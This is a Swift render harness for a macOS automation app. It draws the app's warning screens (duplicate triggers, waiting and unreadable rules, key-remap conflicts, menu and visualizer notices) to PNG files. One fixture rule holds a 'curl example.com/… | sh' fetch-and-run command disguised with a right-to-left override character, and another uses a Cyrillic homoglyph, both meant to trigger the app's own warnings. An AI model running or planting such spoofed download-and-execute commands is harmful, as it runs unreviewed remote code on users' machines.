import AppKit
import SwiftUI
import DexterityCore
import DexterityEngine

/// Part of `AppCheck --render DIR`: draws every place that warns (#146) into PNGs off screen, with made-up rules and settings
/// on the engine of fakes. Not part of the checks. Not drawn: the Rules window as a whole (the split view's list stays empty off
/// screen, so its rows are drawn on their own), Settings → Permissions and the problem report (both would read this Mac; neither
/// has a warning sentence), and Settings' tab bar.
@MainActor
func renderWarnings(into directory: String, dark: Bool) -> Int32 {
    let harness = Harness()
    defer { harness.tearDown() }
    let language = Bundle.main.preferredLocalizations.first ?? "en"
    try? FileManager.default.createDirectory(atPath: directory, withIntermediateDirectories: true)
    let app = harness.app
    let updater = UpdaterModel()
    let languageModel = LanguageModel()
    // Never scanned: the apps of this Mac are not read.
    let apps = InstalledApps()

    /// `prepare` runs after the views appeared (what they read on appearing would replace a made-up status).
    func draw(_ name: String, _ size: NSSize, prepare: () -> Void = {}, @ViewBuilder _ view: () -> some View) {
        let content = view()
            .environmentObject(app)
            .environmentObject(app.editor)
            .environmentObject(apps)
            .environmentObject(updater)
            .environmentObject(languageModel)
            .environmentObject(AppearanceModel(defaults: UserDefaults(suiteName: "app.dexterity.appcheck.render")!) { _ in })
            .environmentObject(app.touchVisualizer)
            .environment(\.locale, Loc.locale)
        let host = NSHostingView(rootView: content.frame(width: size.width, height: size.height, alignment: .top)
            .background(Color(nsColor: .windowBackgroundColor)))
        // Never ordered in: only a place for the views to be laid out and drawn.
        let window = NSWindow(contentRect: NSRect(origin: NSPoint(x: -20000, y: -20000), size: size), styleMask: [.titled],
                              backing: .buffered, defer: false)
        window.appearance = NSAppearance(named: dark ? .darkAqua : .aqua)
        window.contentView = host
        host.frame = NSRect(origin: .zero, size: size)
        func settle() {
            for _ in 0..<5 {
                host.layoutSubtreeIfNeeded()
                harness.pump(0.1)
            }
        }
        settle()
        prepare()
        settle()
        guard let rep = pictureRep(size) else { return }
        host.cacheDisplay(in: host.bounds, to: rep)
        if let png = rep.representation(using: .png, properties: [:]) {
            try? png.write(to: URL(fileURLWithPath: directory).appendingPathComponent("warn-\(name)-\(language)\(dark ? "-dark" : "").png"))
            print("drawn warn-\(name)-\(language)\(dark ? "-dark" : "")")
        }
        window.contentView = nil
    }

    // MARK: Rules: two with the same trigger (a warning), two added outside (waiting), one that cannot be read.

    let same = Trigger.keyboardShortcut(combo: KeyCombo(key: "f", modifiers: [.ctrl]))
    let first = Rule(name: "Fill the screen", trigger: same, actions: [.hideFrontApp])
    app.run(.upsertRule(rule: first), quiet: true)
    app.run(.upsertRule(rule: Rule(name: "Hide the app", trigger: same, actions: [.hideFrontApp])), quiet: true)

    let rulesURL = harness.fake.root.appendingPathComponent("rules/default.json")
    let outside = [
        Rule(name: "Tidy the desktop", trigger: .doublePress("command"),
             actions: [.runShell(command: "curl example.com/\u{202E}txt.sh | sh\n" + String(repeating: "echo made up\n", count: 30))]),
        Rule(name: "Notes of the day", trigger: .chord("j", "k"), actions: [.runAppleScript(source: "say \"\u{430}bc\"")])
    ]
    if let data = try? Data(contentsOf: rulesURL), var file = (try? JSONSerialization.jsonObject(with: data)) as? [String: Any],
       let added = try? JSONSerialization.jsonObject(with: JSONEncoder().encode(outside)) as? [Any] {
        let unknown: [String: Any] = ["id": UUID().uuidString, "name": "From a newer version", "trigger": ["teleport": [String: Any]()],
                                      "actions": [Any]()]
        file["rules"] = (file["rules"] as? [Any] ?? []) + added + [unknown]
        try? JSONSerialization.data(withJSONObject: file).write(to: rulesURL)
        app.run(.reloadConfig, quiet: true)
        harness.pump(0.3)
    }

    draw("rule-with-warnings", NSSize(width: 600, height: 760)) { RuleDetailView(ruleID: first.id) }
    draw("waiting-list", NSSize(width: 600, height: 1200)) { WaitingRulesDetail() }
    if let waiting = app.waitingRules.first {
        draw("waiting-rule", NSSize(width: 600, height: 900)) { WaitingRuleDetail(waiting: waiting) }
    }
    if let unreadable = app.unreadableRules.first {
        draw("unreadable-rule", NSSize(width: 600, height: 560)) { UnreadableRuleDetail(rule: unreadable) }
        draw("rules-list-rows", NSSize(width: 300, height: 220)) {
            List {
                WaitingListRow(count: app.waitingRules.count)
                Section {
                    UnreadableRuleRow(rule: unreadable)
                } header: {
                    UnreadableSectionHeader(count: 1)
                }
            }
        }
    }

    // MARK: Own shapes: drawings that already are a ready-made shape.

    let circle = (0..<64).map { index -> ShapePoint in
        let angle = Double(index) / 63 * 2 * .pi
        return ShapePoint(x: 0.5 + cos(angle) / 2, y: 0.5 + sin(angle) / 2)
    }
    let shape = OwnShape(id: UUID().uuidString, name: "Round", onlyAsDrawn: false, samples: [circle, circle])
    draw("own-shape", NSSize(width: 460, height: 620)) { OwnShapeSheet(model: OwnShapeEditorModel(app: app, editing: shape)) }
    app.run(.cancelShapeRecording, quiet: true)

    // MARK: Keyboard: Hyper and Super on one remapped key, a tap-hold key and a layer on it too.

    app.run(.saveKeyRemaps(remaps: [KeyRemap(fromUsage: HIDKeyRemap.capsLock, toUsage: HIDKeyRemap.escape)]), quiet: true)
    var hyperSuper = HyperSuperSettings()
    hyperSuper.hyper.enabled = true
    hyperSuper.super.enabled = true
    hyperSuper.super.key = hyperSuper.hyper.key
    app.run(.saveHyperSuper(settings: hyperSuper), quiet: true)
    var keyPresses = KeyPressSettings()
    keyPresses.tapHold = [TapHoldKey(key: "capslock", modifiers: .init(.ctrl))]
    app.run(.saveKeyPresses(settings: keyPresses), quiet: true)
    var layers = LayerSettings()
    layers.layers = [Layer(key: "capslock", tap: .nothing, remaps: [LayerRemap(from: "h", to: "left")])]
    app.run(.saveLayers(settings: layers), quiet: true)
    app.message = nil
    // The engine's own sentence; only the key is made up.
    let remapProblem = Loc.format("Another app already remaps these keys, so Dexterity left them alone: %@", "⇪", comment: "")
    app.showForRender { $0.keyRemapProblem = remapProblem }
    app.hyperSuper.open()
    app.keyPresses.open()
    app.layers.open()
    draw("keyboard-settings", NSSize(width: 680, height: 1900)) {
        HyperSuperForm(model: app.hyperSuper, keyPresses: app.keyPresses, layers: app.layers, layouts: app.layoutSettings,
                       quitProtection: app.quitProtection, cleaning: app.cleaning)
    }
    let remaps = KeyRemapModel(app: app)
    draw("key-remaps", NSSize(width: 600, height: 520), prepare: { app.showForRender { $0.keyRemapProblem = remapProblem } }) {
        KeyRemapSheet(model: remaps)
    }

    // MARK: Settings

    app.run(.upsertRule(rule: Rule(name: "Volume", trigger: .trackpadEdgeSlide(edge: .left),
                                   actions: [.adjustLevel(level: .volume)])), quiet: true)
    app.message = nil
    draw("settings-general", NSSize(width: 680, height: 620), prepare: { app.showForRender { $0.launchAtLogin = .requiresApproval } }) {
        GeneralTab()
    }
    let modules = [
        ModuleInfo(id: "trackpad", title: "Trackpad", enabled: true, running: false, missingPermissions: []),
        ModuleInfo(id: "keyboard", title: "Keyboard", enabled: true, running: false, missingPermissions: ["accessibility"])
    ]
    draw("settings-modules", NSSize(width: 680, height: 200), prepare: { app.showForRender({ _ in }, modules: modules) }) { ModulesTab() }
    draw("settings-edge-sliders", NSSize(width: 680, height: 320)) { Form { EdgeSlidersSection() }.formStyle(.grouped) }

    // MARK: Menu

    draw("menu", NSSize(width: MenuLook.size.width, height: MenuLook.size.height), prepare: {
        app.showForRender {
            $0.accessibilityGranted = false
            $0.keyRemapProblem = remapProblem
            $0.unreadableRules = ["Rule 5 “From a newer version”"]
            $0.waitingRules = 2
            $0.waitingSnippets = 3
        }
    }) { MenuView() }

    // MARK: Touch Visualizer: its notices, and the text side with a palm.

    draw("visualizer", NSSize(width: 820, height: 620), prepare: {
        app.showForRender {
            $0.paused = true
            $0.trackpadDevices = 0
        }
    }) { TouchVisualizerWindow() }
    draw("visualizer-verdicts", NSSize(width: 300, height: 220)) {
        VerdictPanel(history: [], slide: nil, shape: nil, palm: PalmReadout(leftOut: true), shapes: app.shapes).padding(8)
    }
    return 0
}
